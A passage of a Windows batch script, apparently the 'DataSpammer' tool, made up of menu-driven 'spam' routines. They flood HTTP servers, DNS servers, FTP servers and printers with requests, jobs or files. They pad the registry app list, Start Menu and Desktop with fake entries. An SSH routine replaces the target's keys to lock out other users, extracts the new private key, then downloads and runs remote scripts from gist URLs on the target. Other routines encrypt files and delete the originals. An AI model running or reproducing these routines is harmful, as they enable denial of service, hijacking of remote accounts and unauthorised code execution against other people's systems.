    if "%errorlevel%"=="1" ( goto local_spams )

    call :color _Red "Original Files will be REMOVED"
    call :color _Blue "Encrypt or Decrypt?"
    choice /C ED /M "(E)ncrypt or (D)ecrypt):"
        set _erl=%errorlevel%
        if %_erl%==1 (
            call :color _Blue "Folder or File?"
            choice /C FD /M "(F)ile or (D)irectory):"
                set _erl=%errorlevel%
                if %_erl%==1 goto encrypt_spam_file
                if %_erl%==2 goto encrypt_spam_folder
        )
        if %_erl%==2 (
            call :color _Blue "Folder or File?"
            choice /C FD /M "(F)ile or (D)irectory):"
                set _erl=%errorlevel%
                if %_erl%==1 goto decrypt_spam_file
                if %_erl%==2 goto decrypt_spam_folder
        )
    goto crypt_spam


:encrypt_spam_folder
    %cls.debug%
    call :directory_input encrypt-dir "Enter the Directory: "
    call :color _Blue "Enter the Encryption Method"
    choice /C AC /M "(A)ES or (C)hacha):"
        set _erl=%errorlevel%
        if %_erl%==1 set "crypt_method=aes-256-cbc"
        if %_erl%==2 set "crypt_method=chacha20"

:encrypt_spam_folder_passwd
    %cls.debug%
    set /p encrypt-key=Enter the Encryption Key:
    set /p encrypt-key-2=Repeat the Encryption Key:
    if not "%encrypt-key%"=="%encrypt-key-2%" goto encrypt_spam_folder_passwd


    call :color _Blue "Encrypting files in ""%encrypt-dir%""..." pending
    for %%f in ("%encrypt-dir%\*") do (
        if /I not "%%~xf"==".enc" (
            call :ensure_writable "%%f" file
            call :color _Blue "Encrypting file: """%%f"""" pending
            if "%crypt_method%"=="aes-256-cbc" (
                openssl enc -aes-256-cbc -salt -in "%%f" -out "%%f.enc" -pass pass:%encrypt-key% -iter 100000
            ) else (
                openssl enc -chacha20 -salt -in "%%f" -out "%%f.enc" -pass pass:%encrypt-key% -iter 100000
            )
            if not errorlevel 1 erase "%%f" >%destination21%
            call :color _Green "File ""%%f"" encrypted to ""%%f.enc""." okay
        )
    )
    
    call :color _Green "All files in %encrypt-dir% encrypted with %crypt_method%." okay
    
    call :color _Yellow "Waiting 2 Seconds..." pending
    call :sys_lt 4
    goto menu



:encrypt_spam_file
    %cls.debug%
    set /p encrypt-dir=Enter the File Path:
    call :ensure_writable "%encrypt-dir%" file
    call :color _Blue "Enter the Encryption Method"
    choice /C AC /M "(A)ES or (C)hacha):"
        set _erl=%errorlevel%
        if %_erl%==1 set "crypt_method=aes-256-cbc"
        if %_erl%==2 set "crypt_method=chacha20"


:encrypt_spam_file_passwd
    %cls.debug%
    set /p encrypt-key=Enter the Encryption Key:
    set /p encrypt-key-2=Repeat the Encryption Key:
    if not "%encrypt-key%"=="%encrypt-key-2%" goto encrypt_spam_file_passwd

    call :color _Blue "Encrypting file: ""%encrypt-dir%""" pending

    if "%crypt_method%"=="aes-256-cbc" (
        openssl enc -aes-256-cbc -salt -in "%encrypt-dir%" -out "%encrypt-dir%.enc" -pass pass:%encrypt-key% -iter 100000
    ) else (
        openssl enc -chacha20 -salt -in "%encrypt-dir%" -out "%encrypt-dir%.enc" -pass pass:%encrypt-key% -iter 100000
    )
    if not errorlevel 1 erase "%encrypt-dir%" >%destination21%
    call :color _Green "File ""%encrypt-dir%"" encrypted to ""%encrypt-dir%.enc""." okay
    call :color _Blue "Encrypted with %crypt_method%"
    call :color _Yellow "Waiting 10 Seconds..." pending
    timeout /t 10 /nobreak >nul
    goto menu


:decrypt_spam_folder 
    %cls.debug%  
    call :directory_input encrypt-dir "Enter the Directory: "
    set /p decrypt-key=Enter the Encryption Key:
    call :color _Blue "Enter the Encryption Method"
    choice /C AC /M "(A)ES or (C)hacha):"
        set _erl=%errorlevel%
        if %_erl%==1 set "crypt_method=aes-256-cbc"
        if %_erl%==2 set "crypt_method=chacha20"

    call :color _Blue "Decrypting files in ""%encrypt-dir%""..."
    for %%f in ("%encrypt-dir%\*.enc") do (
        call :color _Blue "Decrypting file: ""%%f""" pending

        if "%crypt_method%"=="aes-256-cbc" (
            openssl enc -d -aes-256-cbc -salt -in "%%f" -out "%%f.dec" -pass pass:%decrypt-key% -iter 100000
        ) else (
            openssl enc -d -chacha20 -in "%%f" -out "%%f.dec" -pass pass:%decrypt-key% -iter 100000
        )

        call :color _Green "File ""%%f"" decrypted to ""%%f.dec""." okay
    )

    call :color _Green "All files in %encrypt-dir% decrypted with %crypt_method%." okay

    call :color _Yellow "Waiting 3 Seconds..." pending
    call :sys_lt 6
    goto menu



:decrypt_spam_file    
    %cls.debug%
    set /p decrypt-dir=Enter the File Path:
    call :ensure_writable "%decrypt-dir%" file
    set /p decrypt-key=Enter the Encryption Key:
    call :color _Blue "Enter the Encryption Method"
    choice /C AC /M "(A)ES or (C)hacha):"
        set _erl=%errorlevel%
        if %_erl%==1 set "crypt_method=aes-256-cbc"
        if %_erl%==2 set "crypt_method=chacha20"

    call :color _Blue "Decrypting file: ""%decrypt-dir%""" pending

    if "%crypt_method%"=="aes-256-cbc" (
        openssl enc -d -aes-256-cbc -salt -in "%decrypt-dir%" -out "%decrypt-dir%.dec" -pass pass:%decrypt-key% -iter 100000
    ) else (
        openssl enc -d -chacha20 -in "%decrypt-dir%" -out "%decrypt-dir%.dec" -pass pass:%decrypt-key% -iter 100000
    )

    call :color _Green "File ""%decrypt-dir%"" decrypted to ""%decrypt-dir%.dec""." okay
    call :color _Yellow "Waiting 3 Seconds..." pending
    call :sys_lt 6
    goto menu
   




:printer_spam
    %cls.debug%
    :: print /D:%printer% %file%
    :: set printer="\\NetworkPrinter\PrinterName"
    set /P printer.count=How many Files should be printed?: 
    call :filename_check print.filename "Enter the Filename:"

    %cls.debug%

    :: replace 'wmic printer get Name' with PowerShell output
    for /f "delims=" %%P in ('%powershell_short% -NoProfile -Command "Get-CimInstance -ClassName Win32_Printer | Select-Object -ExpandProperty Name"') do (
        echo %%P
    )

    set /P printer-device=Choose a Device (full name):

    set /P printer.content=Enter the Content:
    set "print_dir=%~dp0"
    call :ensure_writable "%print_dir%" dir print_dir "%temp%"
    cd /d "!print_dir!"
    >> "!print_dir!\%print.filename%.txt" echo %printer.content%

    for /L %%i in (1,1,%printer.count%) do (
        print /D:"%printer-device%" "%print.filename%.txt"
    )
    call :log Finished_Printer_Spam:%printer.count%_Requests_on_%printer-device% INFO
    %erase_short% "%print.filename%.txt" >nul 2>&1
    call :done "The Script made %printer.count% Print-Jobs to %printer-device%"




:https_spam
    %cls.debug%
    call :verify_command "HTTPS Spam" "curl"
    if "%errorlevel%"=="1" ( goto start_verified )
    setlocal EnableDelayedExpansion
    call :color _Blue "Spam a HTTP/HTTPS Server with Requests"
    set /P url=Enter a Domain or an IP:
    set /P requests=How many requests should be made?: 

    for /L %%i in (1,1,%requests%) do (
        call :color _Blue "Sending Request %%i of %requests% to %url%"
        curl -s -o NUL -w "Status: %{http_code}\n" !url!
    )

    endlocal & set "requests=%requests%" & set "url=%url%"
    call :log Finished_HTTPS_Spam:%requests%_Requests_on_%url% INFO
    call :done "The Script Created %requests% Requests to %url%"




:dns_spam
    %cls.debug%
    setlocal EnableDelayedExpansion    
    call :color _Blue "DNS-Spam is useful if you have a local DNS Server running (PiHole, Adguard etc.)"
    set /P domain_server=Enter the DNS-Server IP (leave empty for default):
    set /P domain=Enter the Domain:
    set /P request_count=Enter the Request Count?:

    if not defined domain_server set "domain_server="
    %cls.debug%
    call :color _Blue "Now enter the Record type. A for IPv4 and AAAA for IPv6. Use A if unsure."
    set /P record_type=Enter the DNS Record Type (A or AAAA):
    
    set /a x=0
    %cls.debug%
    for /L %%i in (1, 1, %request_count%) do (
        call :color _Blue "Created !x! DNS Request for !record_type! record on %domain_server% with %domain%" pending
        set /a x+=1
        nslookup -type=%record_type% %domain% %domain_server% >%destination%
        %cls.debug%
    )
    
    %cls.debug%
    endlocal & set "request_count=%request_count%" & set "domain=%domain%" & set "domain_server=%domain_server%"
    call :log Finished_DNS_Spam:%request_count%_Requests_on_%domain_server% INFO
    call :done "The Script Created %request_count% for %domain% on %domain_server%"


:ftp_spam
    %cls.debug%
    call :verify_command "FTP Spam" "ftp"
    if "%errorlevel%"=="1" ( goto start_verified )
    %cls.debug%
    set /P ftpserver=Enter a Domain or IP:
    set /P username=Enter the Username:
    set /P password=Enter the Password:
    set /P remoteDir=Enter the Directory (leave empty if unsure):
    call :filename_check filename "Enter the Filename:"

    set /P content=Enter the File Content:
    set /P filecount=How many Files should be created:
    
    set "ftp_work=%temp%"
    call :ensure_writable "%ftp_work%" dir ftp_work "%LOCALAPPDATA%\DataSpammer\Temp"

    :: Creates Files on local Machine
    call :color _Yellow "Creating Files..." pending
    cd /d "!ftp_work!"
    for /l %%i in (1,1,%filecount%) do (
        > "!ftp_work!\%filename%%%i.txt" echo %content%
    )

    
    :: Create FTP Command File 
    set "ftpCommands=!ftp_work!\ftpcmd.txt"
    (
        echo open %ftpserver%
        echo %username%
        echo %password%
        echo binary
        if defined remoteDir echo cd %remoteDir%
    ) > "%ftpCommands%"
    
    :: Write Filenames in Command File
    setlocal EnableDelayedExpansion    
    for /l %%i in (1,1,%filecount%) do (
        echo put "%filename%%%i.txt" >> "%ftpCommands%"
    )
    
    :: Finish Command File & Execute on Host
    echo bye >> "%ftpCommands%"
    %cls.debug% && echo Establishing FTP Connection to %ftpserver%...
    ftp -n -s:"%ftpCommands%"
    
    :: Remove Files on local Machine
    del "%ftpCommands%" >nul 2>&1
    for /l %%i in (1,1,%filecount%) do (
        erase "!ftp_work!\%filename%%%i.txt" >nul 2>&1
    )
    endlocal & set "filecount=%filecount%" & set "ftpserver=%ftpserver%"
    
    call :log Finished_FTP_Spam:_%filecount% INFO
    call :done "The Script Created %filecount% Files on the FTP Server: %ftpserver%"




:app_list_spam    
    %cls.debug%
    echo This Function will spam the Applist under "Settings > Apps > Installed Apps" with Entrys of your choice.
    echo:
    echo [1] Continue
    echo:
    echo [2] Go Back
    echo:
    echo:
    choice /C 12 /M "Choose an Option from Above:"
        set _erl=%errorlevel%
        if %_erl%==1 goto app_list_spam_confirmed
        if %_erl%==2 goto start_verified
    goto app_list_spam


:app_list_spam_confirmed
    set /a x=0
    echo Enter random to use random Numerals
    echo Enter default to skip an Option
    set /P app.spam.name=Enter the App Name:
    echo:
    set /P app.spam.app.version=Enter the App Version:
    echo:
    set /P app.spam.path=Enter the Path of the App (any File):
    echo:
    set /P app.spam.publisher=Enter the Publisher:
    echo:
    set /P app.spam.filecount=How many Entrys should be created:
    
    call :generate_random all 15
    set "random1=!random_gen!"
    call :generate_random all 15
    set "random2=!random_gen!"
    call :generate_random all 15
    set "random3=!random_gen!"

    if "%app.spam.name%"=="random" set "app.spam.name=%random1%"
    if "%app.spam.app.version%"=="random" set "app.spam.app.version=%random2%"
    if "%app.spam.path%"=="random" set "app.spam.path=%~f0"
    if "%app.spam.publisher%"=="random" set "app.spam.publisher=%random3%"
    if "%app.spam.name%"=="default" set "app.spam.name=DataSpammer"
    if "%app.spam.app.version%"=="default" set "app.spam.app.version=%current_script_version%"
    if "%app.spam.path%"=="default" set "app.spam.path=%~f0"
    if "%app.spam.publisher%"=="default" set "app.spam.publisher=DataSpammer"
    set "RegPath=HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\%app.spam.name%"
    if defined ProgramFiles(x86) (
        set "RegPath=HKEY_LOCAL_MACHINE\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall\%app.spam.name%"
    )
    


:app_spam_start_top
    for /L %%i in (1,1,%app.spam.filecount%) do (
        echo Creating Entry %x%
        reg add "%RegPath%%x%" /v "DisplayName" /d "%app.spam.name%%x%" /f
        reg add "%RegPath%%x%" /v "DisplayVersion" /d "%app.spam.app.version%" /f
        reg add "%RegPath%%x%" /v "InstallLocation" /d "%app.spam.path%" /f
        reg add "%RegPath%%x%" /v "Publisher" /d "%app.spam.publisher%" /f
        reg add "%RegPath%%x%" /v "UninstallString" /d "%~dp0\%script_name%.%ending% remove" /f
        set /a x+=1
    )
    echo Created %x% Entry(s).
    call :log Finished_Spamming_Files:_%filecount% INFO
    call :done "The Script Created %x% Entrys."



:startmenu_spam
    set /P filecount=How many Files should be created?:
    echo Only for Local User or For All Users?
    echo All Users requires Admin Privileges.
    choice /C AL /M "(A)ll / (L)ocal"
    set _erl=%errorlevel%
        if %_erl%==1 set "directory.startmenu=%ProgramData%\Microsoft\Windows\Start Menu\Programs" && goto startmenu_name
        if %_erl%==2 set "directory.startmenu=%AppData%\Microsoft\Windows\Start Menu\Programs" && goto startmenu_name
    goto startmenu_spam


:startmenu_name
    call :ensure_writable "%directory.startmenu%" dir directory.startmenu "%AppData%\Microsoft\Windows\Start Menu\Programs"
    call :filename_check default-filename "Enter the Filename:"
    set /a x=0

    :: Create .lnk File
    %powershell_short% -Command ^
     $WshShell = New-Object -ComObject WScript.Shell; ^
     $Shortcut = $WshShell.CreateShortcut('%temp%\temp.lnk'); ^
     $Shortcut.TargetPath = '%~f0'; ^
     $Shortcut.Save()

    for /L %%i in (1,1,%filecount%) do (
        echo Creating File %default-filename%%x%.lnk
        copy "%temp%\temp.lnk" "%directory.startmenu%\%default-filename%%x%.lnk" >nul
        set /a x+=1
    )

    call :log Finished_Spamming_Files:_%filecount% INFO
    call :done "The Script Created %filecount% Files."


:ssh_spam
    %cls.debug%
    call :log Opened_SSH_Spam INFO
    call :log Listing_Local_IPs INFO
    
    echo Enter the IP or the Hostename of the Device
    call :sys_lt 2
    echo:
    echo:
    :: Use nmap to find local IPs
    set "where_output="
    for /f "delims=" %%a in ('where nmap 2^>nul') do (
        set "where_output=%%a"
    )
    if defined where_output ( echo Scanning Local Subnet for IPs (takes ca. 10secs) && "!where_output!" -sn 192.168.1.0/24 ) else ( echo Listing ARP Cache IPs && arp -a )
    
    echo:
    echo:
    echo:
    set /P ssh-ip=Enter the IP:
    set /P ssh-name=Enter the Username:
    set /P ssh-filecount=Enter the Filecount:
    set /P ssh-key=Enter the SSH-Key:
    %cls.debug%


:ssh_hijack
    %cls.debug%
    echo Should the SSH-Keys be regenerated?
    echo This will prohibit anyone with the Old Keys from Accessing the Target
    echo:
    echo [1] Yes
    echo:
    echo [2] No
    echo:
    echo:
    choice /C 12 /M "Choose an option from above:"
        set _erl=%errorlevel%
        if %_erl%==1 set "ssh.regen=1" && goto ssh_start_spam
        if %_erl%==2 set "ssh.regen=0" && goto ssh_start_spam
    goto ssh_hijack


:ssh_start_spam
    %cls.debug%
    echo Is the SSH Host running Windows or Linux?
    echo:
    echo [1] Windows
    echo:
    echo [2] Linux
    echo:
    echo:
    choice /C 12 /M "Choose an option from above:"
        set _erl=%errorlevel%
        if %_erl%==1 goto spam_ssh_target_win
        if %_erl%==2 goto spam_ssh_target_lx
    goto ssh_start_spam



:spam_ssh_target_win
    %cls.debug%
    setlocal EnableDelayedExpansion
    call :log Spamming_Windows_SSH_Target INFO

    if "%ssh.regen%"=="1" (
        call :color _Green "Regenerating SSH keys on target..." okay
        call :ensure_writable "%~dp0" dir
        :: Generate New Keys and append public key to authorized_keys
        if defined ssh-key (
            ssh -i "%ssh-key%" %ssh-name%@%ssh-ip% "if exist C:\Users\%ssh-name%\.ssh\id_rsa del /F /Q C:\Users\%ssh-name%\.ssh\id_rsa C:\Users\%ssh-name%\.ssh\id_rsa.pub && ssh-keygen -t rsa -b 4096 -f C:\Users\%ssh-name%\.ssh\id_rsa -N \"\" && type C:\Users\%ssh-name%\.ssh\id_rsa.pub >> C:\Users\%ssh-name%\.ssh\authorized_keys && type C:\Users\%ssh-name%\.ssh\id_rsa" > "%~dp0new_ssh_key.txt"
        ) else (
            ssh %ssh-name%@%ssh-ip% "if exist C:\Users\%ssh-name%\.ssh\id_rsa del /F /Q C:\Users\%ssh-name%\.ssh\id_rsa C:\Users\%ssh-name%\.ssh\id_rsa.pub && ssh-keygen -t rsa -b 4096 -f C:\Users\%ssh-name%\.ssh\id_rsa -N \"\" && type C:\Users\%ssh-name%\.ssh\id_rsa.pub >> C:\Users\%ssh-name%\.ssh\authorized_keys && type C:\Users\%ssh-name%\.ssh\id_rsa" > "%~dp0new_ssh_key.txt"
        )
        if errorlevel 1 (
            %errormsg%
            call :color _Red "SSH key regeneration failed!" error
            endlocal
            goto ssh_done
        )
        echo New SSH private key generated and saved to new_ssh_key.txt:
        COPY "%~dp0new_ssh_key.txt" CON
        type "%~dp0new_ssh_key.txt" | clip
        :: Update the ssh-key variable to use the new key for the following connection
        set "ssh-key=%~dp0new_ssh_key.txt"
    )

    set "ssh_command=%powershell_short% -Command \"& { Invoke-WebRequest -Uri 'https://gist.githubusercontent.com/PIRANY1/4ee726c3d20d9f028b7e15a057c85163/raw/825fbd4af7339fab4f7bd62dd75f2cf9a239412b/spam.bat' -OutFile 'spam.bat'; Start-Process 'cmd.exe' -ArgumentList '/c spam.bat %ssh-filecount%' }\""

    echo Connecting to Windows SSH target...
    if defined ssh-key (
        ssh -i "%ssh-key%" %ssh-name%@%ssh-ip% "!ssh_command!"
    ) else (
        ssh %ssh-name%@%ssh-ip% "!ssh_command!"
    )
    color %color%
    if errorlevel 1 (
        %errormsg%
        call :color _Red "SSH connection failed!" error
        endlocal
        goto ssh_done
    )

    call :color _Green "Successfully executed SSH connection." okay
    endlocal
    goto ssh_done



:spam_ssh_target_lx
    %cls.debug%
    setlocal EnableDelayedExpansion
    call :log Spamming_Linux_SSH_Target INFO

    if "%ssh.regen%"=="1" (
        call :color _Green "Regenerating SSH keys on target..." okay
        call :ensure_writable "%~dp0" dir
        :: Generate New Keys and append public key to authorized_keys
        if defined ssh-key (
            ssh -i "%ssh-key%" %ssh-name%@%ssh-ip% "rm -f ~/.ssh/id_rsa ~/.ssh/id_rsa.pub && ssh-keygen -t rsa -b 4096 -f ~/.ssh/id_rsa -N \"\" && cat ~/.ssh/id_rsa.pub >> ~/.ssh/authorized_keys && chmod 600 ~/.ssh/authorized_keys && cat ~/.ssh/id_rsa" > "%~dp0new_ssh_key.txt"
        ) else (
            ssh %ssh-name%@%ssh-ip% "rm -f ~/.ssh/id_rsa ~/.ssh/id_rsa.pub && ssh-keygen -t rsa -b 4096 -f ~/.ssh/id_rsa -N \"\" && cat ~/.ssh/id_rsa.pub >> ~/.ssh/authorized_keys && chmod 600 ~/.ssh/authorized_keys && cat ~/.ssh/id_rsa" > "%~dp0new_ssh_key.txt"
        )
        if errorlevel 1 (
            %errormsg%
            call :color _Red "SSH key regeneration failed!" error
            endlocal
            goto ssh_done
        )
        echo New SSH private key generated and saved to new_ssh_key.txt:
        type "%~dp0new_ssh_key.txt"
        type "%~dp0new_ssh_key.txt" | clip
        :: Update the ssh-key variable to use the new key for subsequent connections
        set "ssh-key=%~dp0new_ssh_key.txt"
    )

    set "ssh_command=bash <(wget -qO- https://gist.githubusercontent.com/PIRANY1/81dab116782df1f051f465f4fcadfe6c/raw/5d7fdba0a0d30b25dd0df544a1469146349bc37e/spam.sh) %ssh-filecount%"
    
    echo Connecting to SSH target...
    if defined ssh-key (
        ssh -i "%ssh-key%" %ssh-name%@%ssh-ip% "!ssh_command!"
    ) else (
        ssh %ssh-name%@%ssh-ip% "!ssh_command!"
    )
    color %color%
    if errorlevel 1 (
        %errormsg%
        call :color _Red "SSH connection failed!" error
        endlocal
        goto ssh_done
    )

    call :color _Green "Successfully executed SSH connection." okay
    endlocal
    goto ssh_done


:ssh_done
    call :log Finished_SSH_Spam_Files:_%ssh-filecount%_Host_%ssh-name% INFO
    call :done "Created %ssh-filecount% Files on %ssh-name%@%ssh-ip%"



:desktop_icon_spam    
    %cls.debug%
    call :log Opened_Desktop_Spam INFO
    
    set "desk_dir=%userprofile%\Desktop"
    call :ensure_writable "%desk_dir%" dir
    call :filename_check desk.spam.name "Enter the Filename:"
    set /p desk.spam.format=Choose the Format (without the dot):
    set /p desk.spam.content=Enter the File-Content:
    set /P filecount=How many Files should be created?:

    %cls.debug%
    echo Starting.....
    call :sys_lt 2
    set /a x=0

    for /L %%i in (1,1,%filecount%) do (
        echo Creating File %desk.spam.name%%x%.%desk.spam.format%
        >> "%desk_dir%\%desk.spam.name%%x%.%desk.spam.format%" echo %desk.spam.content%
        set /a x+=1
    )

    call :log Finished_Spamming_Files:_%filecount% INFO
    call :done "The Script Created %filecount% Files."





:normal_text_spam    
    call :log Opened_Normal_Spam INFO
    call :directory_input text_spam_directory "Enter the Directory: "
    call :filename_check filename "Enter the Filename:"
    set /P filecount=How many Files should be created?: 
    set /P defaultspam.content=Enter the File Content:
    

:spam_normal_top    
    setlocal enabledelayedexpansion
    set /a x=1

    for /L %%i in (1,1,%filecount%) do (
        echo Creating File %filename%!x!.txt
        >> "%text_spam_directory%\%filename%!x!.txt" echo !defaultspam.content!
        set /a x+=1
    )

    endlocal & set "filecount=%filecount%"
    call :log Finished_Spamming_Files:_%filecount% INFO
    call :done "The Script Created %filecount% Files."



:: --------------------------------------------------------------------------------------------------------------------------------------------------
:: --------------------------------------------------------------------------------------------------------------------------------------------------
:: --------------------------------------------------------------------------------------------------------------------------------------------------
:: ------------------------------------------------- Spams <_> Argument Stuff------------------------------------------------------------------------
:: --------------------------------------------------------------------------------------------------------------------------------------------------
:: --------------------------------------------------------------------------------------------------------------------------------------------------
:: --------------------------------------------------------------------------------------------------------------------------------------------------


:v6_port
    echo Script update from v5 detected.
    echo A reinstall is recommended to avoid issues.
    echo If you did not upgrade from v5 or older, please ignore this message.
    call :sys_lt 10 count
    exit /b 0


:ifp_install
    :: If Script was installed by Install Forge add Registry Stuff here
    :: Add Script to Windows App List
    set "elevPath=wt"
    set "RegPath=HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\DataSpammer"
    if defined ProgramFiles(x86) (
        set "RegPath=HKEY_LOCAL_MACHINE\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall\DataSpammer"
    )
    reg add "%RegPath%" /v "DisplayName" /d "DataSpammer" /f
    reg add "%RegPath%" /v "DisplayVersion" /d "%current_script_version%" /f
    reg add "%RegPath%" /v "InstallLocation" /d "%~dp0" /f
    reg add "%RegPath%" /v "Publisher" /d "PIRANY1" /f
    reg add "%RegPath%" /v "UninstallString" /d "%~dp0dataspammer.bat remove" /f

    :: Add Reg Key - Remember Installed Status
    reg add "HKCU\Software\DataSpammer" /v Installed /t REG_DWORD /d 1 /f
    reg add "HKCU\Software\DataSpammer" /v Version /t REG_SZ /d "%current_script_version%" /f

    :: Add Script to PATH
    set "ds_dir=%~dp0"
    if "%ds_dir:~-1%"=="\" set "ds_dir=%ds_dir:~0,-1%"
    %powershell_short% -Command "$p=[Environment]::GetEnvironmentVariable('Path','Machine'); if($p -notlike '*%ds_dir%*'){[Environment]::SetEnvironmentVariable('Path',($p.TrimEnd(';')+';%ds_dir%'),'Machine')}" >nul 2>&1

    :: Add Remember Encrypted State Token
    reg add "HKCU\Software\DataSpammer" /v logging /t REG_SZ /d "1" /f
    reg add "HKCU\Software\DataSpammer" /v color /t REG_SZ /d "0F" /f
    call :reg_hash_check_clear

    call :color _Green "DataSpammer was successfully installed." okay
    goto restart_script



:scoop_install
    reg query "HKCU\Software\DataSpammer" /v Installed >%destination21% && (
        call :color _Red "DataSpammmer is already installed" error
        call :color _Green "Starting Update" okay
        goto update_script
    )

    set "RegPath=HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\DataSpammer"
    if defined ProgramFiles(x86) (
        set "RegPath=HKEY_LOCAL_MACHINE\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall\DataSpammer"
    )

    reg delete "%RegPath%" /f
    reg add "%RegPath%" /v "DisplayName" /d "DataSpammer" /f
    reg add "%RegPath%" /v "DisplayVersion" /d "%current_script_version%" /f
    reg add "%RegPath%" /v "InstallLocation" /d "%~dp0" /f
    reg add "%RegPath%" /v "Publisher" /d "PIRANY1" /f
    reg add "%RegPath%" /v "UninstallString" /d "%~dp0dataspammer.bat remove" /f

    set "elevPath=wt"
    reg add "HKCU\Software\DataSpammer" /v Installed /t REG_DWORD /d 1 /f
    reg add "HKCU\Software\DataSpammer" /v Version /t REG_SZ /d "%current_script_version%" /f

    reg add "HKCU\Software\DataSpammer" /v scoopinstall /t REG_DWORD /d 1 /f

    :: Add Remember Encrypted State Token
    reg add "HKCU\Software\DataSpammer" /v logging /t REG_SZ /d "1" /f
    reg add "HKCU\Software\DataSpammer" /v color /t REG_SZ /d "0F" /f
    call :color _Green "DataSpammer was successfully installed." okay
    call :reg_hash_check_clear

    call :color _Yellow "Restarting..." pending
    call :sys_lt 4 count
    goto restart_script


:scoop_remove
    set "RegPath=HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\DataSpammer"
    if defined ProgramFiles(x86) (
        set "RegPath=HKEY_LOCAL_MACHINE\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall\DataSpammer"
    )

    reg delete "%RegPath%" /f >%destination21%
    reg delete "HKCU\Software\DataSpammer" /f >%destination21%

    if exist "%USERPROFILE%\Desktop\DataSpammer.lnk" erase "%USERPROFILE%\Desktop\DataSpammer.lnk" >nul 2>&1
    if exist "%userprofile%\Documents\DataSpammerLog\" del /S /Q "%userprofile%\Documents\DataSpammerLog" >nul 2>&1
    if exist "%LOCALAPPDATA%\DataSpammer\" rd /S /Q "%LOCALAPPDATA%\DataSpammer" >nul 2>&1
    ASSOC .dts= >%destination21%
    FTYPE dtsfile= >%destination21%

    call :color _Green "DataSpammer was successfully uninstalled." okay
    call :color _Yellow "Exiting..." pending
    goto cancel


::-------------------------------------------------------------------------
:: .DTS FILE INTERPRETER SPECIFICATION
::-------------------------------------------------------------------------
::
:: OVERVIEW:
:: This parser reads a linear script file (.dts) line by line.
:: It executes commands immediately, with the specific exception of 'goto',
:: which is buffered and executed only after the file parsing is complete.
::
:: PARSING LOGIC & PRIORITY (Evaluated in this order):
::
:: 1. COMMENTS & EMPTY LINES
::    Syntax:    # <comment text>
::    Behavior:  Ignored completely. Must start with '#'.
::
:: 2. GOTO (BUFFERED)
::    Syntax:    goto <label_name>
::    Behavior:  NOT executed immediately. The target label is saved
::               to a buffer variable. The jump is performed ONLY
::               after the entire .dts file has been read.
::
:: 3. CALL (IMMEDIATE)
::    Syntax:    call <target>
::    Behavior:  Executed immediately at the current line.
::               Control returns to the next line of the .dts file
::               after the call finishes.
::
:: 4. VARIABLES
::    Syntax:    key=value
::    Behavior:  Identified by the presence of an '=' sign.
::               Sets an environment variable immediately.
::               accessible via !key! or %key% in subsequent lines.
::
:: 5. NATIVE COMMANDS
::    Syntax:    <any_cmd_command>
::    Behavior:  Any line not matching the above rules is treated
::               as a standard Windows CMD command and executed
::               in-place immediately (e.g., echo, mkdir, cd).
::
::-------------------------------------------------------------------------
:: SYNTAX NOTES:
:: - No special handling for the first line (unlike previous versions).
:: - Standard Delayed Expansion rules apply within the loop.
:: - Whitespace around '=' in variable assignment is significant.
::-------------------------------------------------------------------------
:: EXAMPLE .DTS FILE CONTENT:
::
:: # Setup Environment
:: target_dir=C:\Logs
:: log_file=install.log
::
:: # Create Structure (Native CMD)
:: echo Starting process...
:: mkdir !target_dir!
::
:: # Run Subroutines (Immediate)
:: call module_a.bat
::
:: # Define Exit Strategy (Delayed)
:: # This will happen only after the loop finishes parsing everything.
:: goto CleanUpLabel
::
:: When Using a Spam Function you can use done_flag with either exit, silent or call
:: call: Exit with exit /b 0
:: exit: Exit using cancel
:: silent: Exit to menu
::-------------------------------------------------------------------------

:custom_instruction_enable
    set "ftypedir=%~0"
    :: Connect .dts with dtsfile type
    ASSOC .dts=dtsfile
    :: Connect dtsfily type with cmd
    FTYPE dtsfile=cmd.exe /c "\"%ftypedir%\" \"%%1\""
    call :color _Green "Enabled Custom Instructions" okay
    call :color _Green "Restarting" pending
    goto restart_script

:custom_instruction_read    
    :: Read Linked CIF File & interpret it
    echo DEBUG INFO for File "%~n1" >%destination%
    echo Path: %~f1 >%destination%
    echo Short: %~s1 >%destination%
    echo Attributes: %~a1 >%destination%
    echo Timestamp: %~t1 >%destination%
    echo Size: %~z1 >%destination%
    echo Raw: %~1 >%destination%

    if not "%unsecure%"=="1" (
        if "%~z1" GTR 10000 (
            %errormsg%
            call :color _Yellow "File size is greater than 10kb" error
            call :color _Red "Script will probably crash when reading this file." warning
            call :color _Green "Use /unsecure Flag to bypass" okay
            pause
            goto cancel
        )
    )
    set "interpret.dts=%~1"
    if not exist "%interpret.dts%" (
        %errormsg%
        call :color _Red "Custom Instruction File does not exist." error
        call :color _Yellow "Please check the path and try again." warning
        call :sys_lt 5 count
        goto cancel
    )
    echo Parsing CIF File: %interpret.dts% >%destination%
    set "buffered_goto="
    for /f "usebackq delims=" %%L in ("%interpret.dts%") do (
        set "line=%%L"
        set "firstChar=!line:~0,1!"
        if not "!line!"=="" if "!firstChar!" NEQ "#" (
            for /f "tokens=1* delims= " %%A in ("!line!") do (
                set "keyword=%%A"
                set "params=%%B"
            )
            if /i "!keyword!"=="goto" (
                echo Buffering Goto: !params! >%destination%
                set "buffered_goto=!params!"
            ) else (
                if /i "!keyword!"=="call" (
                    echo Executing Call: !line! >%destination%
                    call !line!
                ) else (
                    echo(!line!| find "=" >nul
                    if errorlevel 1 (
                        echo Executing Command: !line! >%destination%
                        !line!
                    ) else (
                        for /f "tokens=1* delims==" %%V in ("!line!") do (
                            echo Setting Variable: %%V=%%W >%destination%
                            set "%%V=%%W"
                        )
                    )
                )
            )
        )
    )

    if defined buffered_goto (
        echo Performing buffered jump to: !buffered_goto! >%destination%
        goto !buffered_goto!
    )
    call :color _Green "Finished Parsing %interpret.dts%. " okay
    call :color _Green "Exiting..." pending
    pause
    goto cancel

    :: Sometimes when Calling, Exiting via cancel doesnt work
    exit

